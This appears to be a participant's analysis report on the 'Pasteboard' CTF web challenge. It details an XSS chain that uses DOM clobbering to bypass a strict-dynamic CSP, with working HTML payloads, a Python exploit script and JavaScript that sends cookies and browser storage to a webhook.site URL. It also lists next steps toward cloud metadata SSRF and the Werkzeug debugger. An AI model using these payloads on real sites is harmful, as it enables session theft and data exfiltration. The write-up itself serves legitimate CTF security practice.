# Pasteboard CTF Challenge - Analysis Report

**Challenge:** Pasteboard
**Category:** Web
**Points:** 500
**Solves:** 0
**Flag Format:** `uoftctf{printable_string_here}`
**Author:** SteakEnthusiast
**Target:** `https://pasteboard-5e194e675923a135.chals.uoftctf.org`

---

## Executive Summary

We have achieved **full XSS execution** in the admin bot's browser via DOM clobbering, bypassing CSP's `strict-dynamic` policy. The exploit is **confirmed working** - we receive webhook callbacks from the bot's browser. However, the flag is not exposed in any location accessible to JavaScript. The provided source code defines `FLAG` but never uses it, suggesting the deployed version differs or there's an additional exploitation step required.

---

## 1. Known Facts and Verified Behaviors

### Application Architecture
- **Stack:** Flask (Werkzeug/3.1.4, Python/3.11.14) + Selenium HeadlessChrome/143.0.0.0
- **Storage:** In-memory dictionary (`NOTES = {}`)
- **Authentication:** None - all notes are public
- **Bot behavior:** Visits URL, waits 30 seconds, quits

### Content Security Policy
```
default-src 'self';
base-uri 'none';
object-src 'none';
img-src 'self' data:;
style-src 'self';
connect-src *;
script-src 'nonce-{random}' 'strict-dynamic'
```

**Key CSP observations:**
- `strict-dynamic` allows dynamically created scripts to execute if created by trusted scripts
- `connect-src *` allows fetch/XHR to any origin (critical for exfiltration)
- `img-src 'self' data:` blocks image-based exfiltration to external URLs
- Nonce is random per request (not predictable)

### Template Rendering (XSS Sink)
- **Location:** `view.html` line 18: `<div id="injected">{{ msg|safe }}</div>`
- **Behavior:** Note body is rendered WITHOUT HTML escaping
- Raw content also in `<template id="rawMsg">{{ msg | e }}</template>` (escaped)
- DOMPurify sanitizes content client-side for `#card`, but DOM clobbering happens first

### Bot Source Code (bot.py) - CRITICAL
```python
FLAG = "uoftctf{fake_flag}"  # DEFINED BUT NEVER USED

def visit_url(target_url):
    driver = webdriver.Chrome(options=options)
    try:
        driver.get(target_url)
        time.sleep(30)
    finally:
        driver.quit()
```

**Critical observation:** FLAG variable exists but is NEVER:
- Set as a cookie
- Injected into window/document
- Served at any endpoint
- Used in any way

---

## 2. Verified Exploit Chain

### DOM Clobbering + CSP Bypass - CONFIRMED WORKING

**Payload:**
```html
<form id="renderConfig"><input name="mode" value="x"></form>
<form id="errorReporter"><input name="path" value="data:text/javascript,fetch('https://WEBHOOK?c='+document.cookie)"></form>
```

**Mechanism:**
1. **DOM Clobber `window.renderConfig`:**
   - `<form id="renderConfig">` creates `window.renderConfig`
   - `<input name="mode">` makes `window.renderConfig.mode` return the input element

2. **Trigger Error in app.js:**
   ```javascript
   const cfg = window.renderConfig || {...};
   const mode = cfg.mode.toLowerCase();  // THROWS - HTMLInputElement has no toLowerCase()
   ```

3. **handleError() is called:**
   ```javascript
   const c = window.errorReporter || { path: "/telemetry/error-reporter.js" };
   const p = c.path && c.path.value ? c.path.value : String(c.path);
   // c.path.value = our controlled URL
   ```

4. **Dynamic script creation:**
   - New `<script>` element created with attacker-controlled `src`
   - `'strict-dynamic'` CSP allows execution since created by trusted script

**Result:** External JavaScript executes in bot's browser context - VERIFIED via webhook callbacks

---

## 3. Observed Artifacts and Evidence

### Webhook Requests Received (Production Server)

| Timestamp (UTC) | Data Exfiltrated | Result |
|-----------------|------------------|--------|
| 01:44:30 | `document.cookie` | **Empty string** |
| 01:45:21 | cookies, localStorage, sessionStorage | **All empty** |
| 01:46:42 | Notes search (15 notes), flag patterns | **No flags found** |
| 01:47:29 | Endpoint responses (/, /note/new, /report) | **Standard HTML** |
| 01:49:26 | Window properties, response headers | **No flag-related data** |

### Bot Browser Context (Captured)
```json
{
  "cookie": "",
  "localStorage": "{}",
  "sessionStorage": "{}",
  "domain": "127.0.0.1",
  "origin": "http://127.0.0.1:5000",
  "userAgent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/143.0.0.0 Safari/537.36"
}
```

### Network Reachability from Bot
| Target | Status |
|--------|--------|
| `http://127.0.0.1:5000/*` | Reachable |
| `http://localhost:5000/*` | Reachable |
| `http://localhost:3000` | Connection refused |
| `http://localhost:8080` | Connection refused |
| `http://127.0.0.1:6379` (Redis) | Connection refused |
| External webhooks (webhook.site) | Reachable |
| Cloud metadata (169.254.169.254) | Not tested |

---

## 4. Techniques Attempted and Results

### Successful Techniques
| Technique | Status | Notes |
|-----------|--------|-------|
| HTML injection via `{{ msg\|safe }}` | ✅ Works | Unescaped output |
| DOM clobbering `window.renderConfig` | ✅ Works | Form + input |
| DOM clobbering `window.errorReporter` | ✅ Works | Form + input |
| Triggering JavaScript error | ✅ Works | toLowerCase on element |
| Dynamic script injection | ✅ Works | Via handleError() |
| CSP bypass via `'strict-dynamic'` | ✅ Works | Script executes |
| Fetch to external webhook | ✅ Works | connect-src * |
| Data exfiltration | ✅ Works | Receives webhook callbacks |

### Failed Techniques (No Data Found)
| Technique | Status | Notes |
|-----------|--------|-------|
| Cookie theft | ❌ Failed | `document.cookie` is empty |
| localStorage exfiltration | ❌ Failed | Returns `{}` |
| sessionStorage exfiltration | ❌ Failed | Returns `{}` |
| Hidden DOM element search | ❌ Failed | None found |
| Flag pattern search in notes | ❌ Failed | No `uoftctf{` matches |
| Admin endpoint enumeration | ❌ Failed | All tested endpoints 404 |
| Window property enumeration | ❌ Failed | No flag/secret/ctf props |
| Response header inspection | ❌ Failed | Standard headers only |
| Internal service scanning | ❌ Failed | Only port 5000 open |

---

## 5. Invalid Hypotheses and Misdirections

### Hypothesis 1: Flag is in Cookie
**Status:** ❌ DISPROVEN
**Evidence:** `document.cookie` consistently returns empty string across 5+ tests
**Time spent:** ~30 minutes

### Hypothesis 2: Flag is in localStorage/sessionStorage
**Status:** ❌ DISPROVEN
**Evidence:** Both storage mechanisms return `{}`
**Time spent:** ~10 minutes

### Hypothesis 3: Flag is in a Hidden Note
**Status:** ❌ DISPROVEN
**Evidence:** Searched all 15+ notes for `uoftctf` pattern - none found
**Time spent:** ~20 minutes

### Hypothesis 4: Flag is at Admin-only Endpoint
**Status:** ❌ DISPROVEN
**Evidence:** Tested `/admin`, `/flag`, `/api/flag`, `/secret`, `/debug` - all return 404
**Time spent:** ~25 minutes

### Hypothesis 5: Flag is in Response Headers
**Status:** ❌ DISPROVEN
**Evidence:** Captured headers contain only standard fields (content-type, server, date, CSP)
**Time spent:** ~10 minutes

### Hypothesis 6: Flag is in Window Global Variables
**Status:** ❌ DISPROVEN
**Evidence:** Enumerated all window properties containing "flag", "secret", "ctf" - none found
**Time spent:** ~15 minutes

### Hypothesis 7: Bot Sets HttpOnly Cookie
**Status:** ⚠️ UNCERTAIN
**Evidence:** Can't directly verify HttpOnly, but requests with `credentials: 'include'` show no difference in responses. More likely: no cookies exist at all.
**Time spent:** ~15 minutes

### Hypothesis 8: Flag in Pre-existing Note
**Status:** ❌ DISPROVEN
**Evidence:** Only user-created notes exist; no pre-seeded content with flag
**Time spent:** ~15 minutes

---

## 6. Remaining Uncertainties

### High Priority Questions

1. **Where is the flag stored on production?**
   - Source code shows `FLAG` variable but it's never used
   - Production deployment MUST differ from provided source
   - Possible: environment variable, modified bot.py, external service

2. **Is the challenge misconfigured?**
   - 0 solves could indicate broken challenge deployment
   - OR could indicate extreme difficulty (500 points)

3. **Is there a different/additional attack vector?**
   - XSS might be step 1 of a multi-stage chain
   - Could need: SSRF, prototype pollution, race condition, etc.

### Medium Priority Questions

4. **Are there internal services we haven't discovered?**
   - Only scanned common ports (5000, 3000, 8080, 6379)
   - Could be non-standard ports or hostnames (docker internal)

5. **Is the flag in environment variables?**
   - JavaScript can't directly access server-side env vars
   - Would need SSRF to `/proc/self/environ` or similar

6. **Does the telemetry endpoint have hidden functionality?**
   - `/telemetry/report` accepts POST, returns 204
   - Might trigger server-side processing with side effects

### Low Priority Questions

7. **Is there a timing-based attack?**
   - Bot waits 30 seconds - intentionally long
   - Could be race condition window

8. **Is there prototype pollution potential?**
   - DOMPurify + custom object handling
   - Might enable additional attacks

---

## 7. Prioritized Next Steps

### Tier 1 - High Priority (Try First)

1. **Check CTF communications**
   - Discord/forums for hints or challenge issues
   - Confirm other teams experiencing same problem

2. **Flask Debug Mode / Werkzeug Debugger**
   - Try `/__debug__/`, `/?__debugger__=yes`
   - Look for PIN-based console access

3. **Environment Variable Leak via SSRF**
   - Try fetching `file:///proc/self/environ`
   - Check if fetch supports file:// protocol

4. **Cloud Metadata Service**
   - AWS: `http://169.254.169.254/latest/meta-data/`
   - GCP: `http://metadata.google.internal/`
   - May reveal secrets/tokens

5. **Modified bot.py hypothesis**
   - Production bot likely sets cookie via env var
   - Check if FLAG comes from `os.environ.get('FLAG')`

### Tier 2 - Medium Priority

6. **Telemetry Endpoint Exploitation**
   - POST crafted JSON to `/telemetry/report`
   - Check for SSRF, command injection, or side effects

7. **Prototype Pollution**
   - Research DOMPurify bypasses
   - Test `__proto__` injection in note content

8. **Service Worker Registration**
   - Check if we can register a service worker
   - Intercept subsequent bot requests

9. **DNS Rebinding**
   - 30-second window is sufficient
   - Requires external DNS infrastructure

### Tier 3 - Lower Priority

10. **WebSocket/EventSource endpoints**
11. **Cache poisoning attacks**
12. **Race conditions during 30s wait**
13. **Contact CTF organizers if all else fails**

---

## 8. Working Exploit Code

### Minimal Payload
```html
<form id="renderConfig"><input name="mode" value="x"></form>
<form id="errorReporter"><input name="path" value="data:text/javascript,fetch('https://webhook.site/YOUR-UUID?c='+document.cookie)"></form>
```

### Python Exploit Script
```python
import requests
import urllib.parse

REMOTE_URL = "https://pasteboard-5e194e675923a135.chals.uoftctf.org"
WEBHOOK_URL = "https://webhook.site/YOUR-UUID"

# Create exfiltration payload
js = f"fetch('{WEBHOOK_URL}?cookie='+encodeURIComponent(document.cookie))"
payload = f'<form id="renderConfig"><input name="mode" value="x"></form>'
payload += f'<form id="errorReporter"><input name="path" value="data:text/javascript,{urllib.parse.quote(js)}"></form>'

# Create note
resp = requests.post(f"{REMOTE_URL}/note/new",
    data={"title": "Exploit", "body": payload},
    allow_redirects=False)
note_path = resp.headers.get('Location')
print(f"Note created: {note_path}")

# Submit to bot (must use localhost URL format)
bot_url = f"http://127.0.0.1:5000{note_path}"
bot_resp = requests.post(f"{REMOTE_URL}/report", data={"url": bot_url})
print(f"Submitted to bot: {bot_resp.status_code}")
print(f"Check webhook for results: {WEBHOOK_URL}")
```

### Comprehensive Exfil Payload
```javascript
var data = {
  cookie: document.cookie,
  localStorage: JSON.stringify(localStorage || {}),
  sessionStorage: JSON.stringify(sessionStorage || {}),
  url: location.href
};
fetch('https://webhook.site/YOUR-UUID?data=' + encodeURIComponent(JSON.stringify(data)));
```

---

## 9. Files Reference

| File | Purpose | Key Info |
|------|---------|----------|
| `src/app.py` | Flask application | Routes, CSP, note storage |
| `src/bot.py` | Selenium bot | FLAG defined but UNUSED |
| `src/static/app.js` | Client-side JS | DOM clobbering vulnerability |
| `src/templates/view.html` | Note display | `{{ msg\|safe }}` XSS sink |
| `src/static/dompurify.min.js` | Sanitization | Not relevant to exploit |

### Endpoints
| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/` | GET | List all notes |
| `/note/new` | GET/POST | Create note |
| `/note/<id>` | GET | View note (XSS sink) |
| `/report` | GET/POST | Submit URL to bot |
| `/telemetry/error-reporter.js` | GET | Error reporting script |
| `/telemetry/report` | POST | Telemetry receiver (204) |

---

## 10. Local vs Production Differences

### Local Testing (Docker)
- Modified `bot.py` to set cookie: **FLAG captured successfully**
- Confirmed exploit chain works end-to-end

### Production Server
- Original `bot.py` doesn't set cookie
- Exploit executes but no flag data available
- Production must have different configuration

---

## 11. Conclusion

The XSS exploitation via DOM clobbering is **complete and verified working**. JavaScript executes in the admin bot's browser context with full capabilities. The bottleneck is the **flag location** - it's not exposed anywhere JavaScript can access.

**Key Finding:** The provided source code's FLAG variable is decorative only - it's defined but never used. The production deployment MUST differ.

**Most Likely Scenarios:**
1. Challenge is misconfigured (bot doesn't set flag cookie)
2. Production bot.py reads FLAG from environment and sets it
3. Additional vulnerability chain required beyond XSS
4. Flag is accessible via SSRF to internal service

**Recommended Next Action:**
1. Check CTF Discord/forums for hints
2. Try SSRF to cloud metadata endpoints
3. Investigate Flask debug mode endpoints

---

*Last Updated: 2026-01-11 02:05 UTC*
*Total Analysis Time: ~3.5 hours*

---

## 12. Latest Session Update

### Current Status
- **Remote server:** Currently showing "instance starting up" page - challenge appears to be restarting
- **Local testing:** Fully working with modified bot.py (sets cookie)
- **Exploit script:** Created `exploit.py` with three modes: cookie, ssrf, full

### Verified Local Results (with modified bot.py)
```json
{
  "cookie": "flag=uoftctf{fake_flag}",
  "localStorage": "{}",
  "sessionStorage": "{}",
  "url": "http://127.0.0.1:5000/note/...",
  "domain": "127.0.0.1"
}
```

### Key Finding About Original Source
The ORIGINAL `bot.py` from `pasteboard.zip`:
```python
def visit_url(target_url):
    driver = webdriver.Chrome(options=options)
    try:
        driver.get(target_url)  # NO COOKIE SET
        time.sleep(30)
    finally:
        driver.quit()
```

The FLAG variable is defined but **NEVER USED** in the original source. Production MUST use a different version that:
1. Reads FLAG from environment variable, AND
2. Actually sets it as a cookie

### Next Steps When Remote Returns
1. Try `--mode cookie` first to verify if production sets cookie
2. If empty, try `--mode ssrf` to access cloud metadata
3. Try `--mode full` for comprehensive exfiltration
4. Check if flag might be in environment variables via SSRF

### Usage
```bash
# Cookie exfiltration (default)
python3 exploit.py https://pasteboard-xxx.chals.uoftctf.org https://webhook.site/YOUR-UUID

# SSRF to cloud metadata
python3 exploit.py https://pasteboard-xxx.chals.uoftctf.org https://webhook.site/YOUR-UUID --mode ssrf

# Full exfiltration
python3 exploit.py https://pasteboard-xxx.chals.uoftctf.org https://webhook.site/YOUR-UUID --mode full
```
